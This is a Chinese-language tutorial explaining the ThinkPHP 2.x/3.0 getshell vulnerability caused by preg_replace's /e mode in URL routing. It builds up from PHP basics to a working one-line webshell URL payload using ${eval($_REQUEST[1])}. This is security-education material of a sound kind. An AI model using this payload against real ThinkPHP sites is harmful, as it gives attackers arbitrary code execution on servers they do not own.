# ThinkPHP

ThinkPHP是一个快速、兼容而且简单的轻量级国产PHP开发框架，遵循Apache 2开源协议发布，使用面向对象的开发结构和MVC模式，融合了Struts的思想和TagLib标签库，RoR的ORM映射和ActiveRecord模式

ThinkPHP可以支持windows/Unix/Linux等服务器环境，正式版需要PHP5.0以上版本，支持Mysql、PgSQL、Sqlite等多种数据库以及PDO扩展

## 2.x/3.0 Getshell

在ThinkPHP 2.x以及3.0版本中，使用preg_replace正则替换方法的可执行模式来匹配路由，PHP会将preg_replace替换后的内容作为PHP代码执行

```php
function preg_replace(
    string|array $pattern,
    string|array $replacement,
    string|array $subject,
    int $limit = -1,
    int &$count = null
): string|array|null
```

搜索 `subject` 中匹配 `pattern` 的部分，以 `replacement` 进行替换

- `pattern`：要搜索的模式。可以是一个字符串或字符串数组
- `replacement`：用于替换的字符串或字符串数组
- `subject`：要进行搜索和替换的字符串或字符串数组
- `limit`：每个模式在每个 `subject` 上进行替换的最大次数。默认是 `-1`(无限)

- `count`：如果指定，将会被填充为完成的替换次数

**示例**

将`Hello, World!`中的`World`替换为`PHP`

```php
<?php
// World -> PHP
$pattern = 'World';
$replacement = 'PHP';
$subject = 'Hello World!';
$result = preg_replace($pattern, $replacement, $subject);
echo $result;
```

> ![](img/1.png)

其中pattern可以是正则表达式，用于匹配特定格式的内容，例如忽略大小写`\i`

```java
<?php
// World -> PHP
$pattern = '/world/i';
$replacement = 'PHP';
$subject = 'Hello WORLD!';
echo preg_replace($pattern, $replacement, $subject);
```

而preg_replace有一个`/e`可执行模式，会将replacement中的内容作为PHP代码执行

```java
<?php
// World -> PHP
$pattern = '/world/ei';
$replacement = 'print_r(1);';
$subject = 'Hello WORLD!';
echo preg_replace($pattern, $replacement, $subject);
```

> ![](img/2.png)

在ThinkPHP源码中存在这样一段

```php
$depr = '\/';
$paths = explode($depr, trim($_SERVER['PATH_INFO'], '/'));
$res = preg_replace('/(\w+)' . $depr . '([^' . $depr . '\/]+)/e', '$var[\'\\1\']="\\2";', implode($depr, $paths));
```

先来分析这个复杂的正则表达式

```php
'/(\w+)' . $depr . '([^' . $depr . '\/]+)/e'
```

这个表达式可以更直观地表示为

```php
/(\w+)\/([^\/\/]+)/e
```

匹配的是 `x/x`的内容，即将路由地址以左斜线划分为一个个参数，这在Web开发中比较好理解，匹配连续的两个参数

> ![](img/5.png)

然后来看replacement

```php
'$var[\'\\1\']="\\2";'
```

它的作用是用第二个参数替换第一个参数，如下

```php
<?php
$depr = '\/';
$res = preg_replace('/(\w+)' . $depr . '([^' . $depr . '\/]+)/e', '$var[\'\\1\']="\\2";', '/1/2/3/4');
echo $res;
```

> ![](img/6.png)

这里不需要深究其原理，我们需要知道，replacement用第二个参数替换了第一个参数，那么在传入payload时，如果payload位于第一个参数位置，就会被replacement替换，所以需要放在偶数位参数

所以我们直接构建一个`1/phpinfo()/3/4`就可以进行攻击吗？访问ThinkPHP2的`index.php`，传入`s=1/phpinfo()/3/4`，`$paths`来源于这个参数

> ![](img/7.png)

可以看到没有任何反应，因为这里的phpinfo()会被当做字符串处理

```php
<?php
$depr = '\/';
$res = preg_replace('/(\w+)' . $depr . '([^' . $depr . '\/]+)/e', '$var[\'\\1\']="\\2";', '1/phpinfo()/3/4');
echo $res;
```

> ![](img/8.png)

这里的注入点`\\2`使用双引号包裹，php实际执行的只是普通的字符串赋值，可以把`/e`删除来观察

> ![](img/9.png)

所以想要实际执行php代码，需要找到一个能够在字符串中执行代码的方式。在php中，双引号支持模板引擎，可以在双引号中使用`${}`语法来解析变量，而这里的变量不仅限于变量插值，还包括可变变量

```php
// 可变变量
$a = 'a';
$b = 'b';
$ab = 'c';
$c = ${'a' . 'b'};
echo $c;
```

所以双引号中支持以下写法

```java
<?php
$ab = 1;
$a = "${'a' . 'b'}";
echo $a;
```

> ![](img/10.png)

那么直接试试phpinfo()函数呢？

> ![](img/11.png)

抛出了语法异常，因为双引号下的`${}`默认解析为变量插值，而变量名中不允许出现括号。只要保证PHP不将其解析为插值即可，有两种方式，第一种是使用错误抑制符`@`，PHP就会将其作为表达式处理；第二种是外部添加一个括号`${(phpinfo())}`，PHP也会将其作为表达式的一部分处理

```php
<?php
$a = "${(print_r(123))}";
echo $a;
$b = "${@print_r(456)}";
echo $b;
```

> ![](img/12.png)

回到ThinkPHP中，payload就可以这样来构建了，不过其实ThinkPHP中后端能直接解析可变变量，也就不需要错误抑制符和括号了。需要注意的是ThinkPHP中传入参数的位置应当是第四个及其以后，因为第二个参数是ThinkPHP的控制器位置，从第四个开始才进入preg_replace的范围

> ![](img/13.png)

php会对引号进行转译，所以在构建一句话木马时只能使用数字

```url
index.php?s=1/2/3/${eval($_REQUEST[1])}
```

> ![](img/14.png)

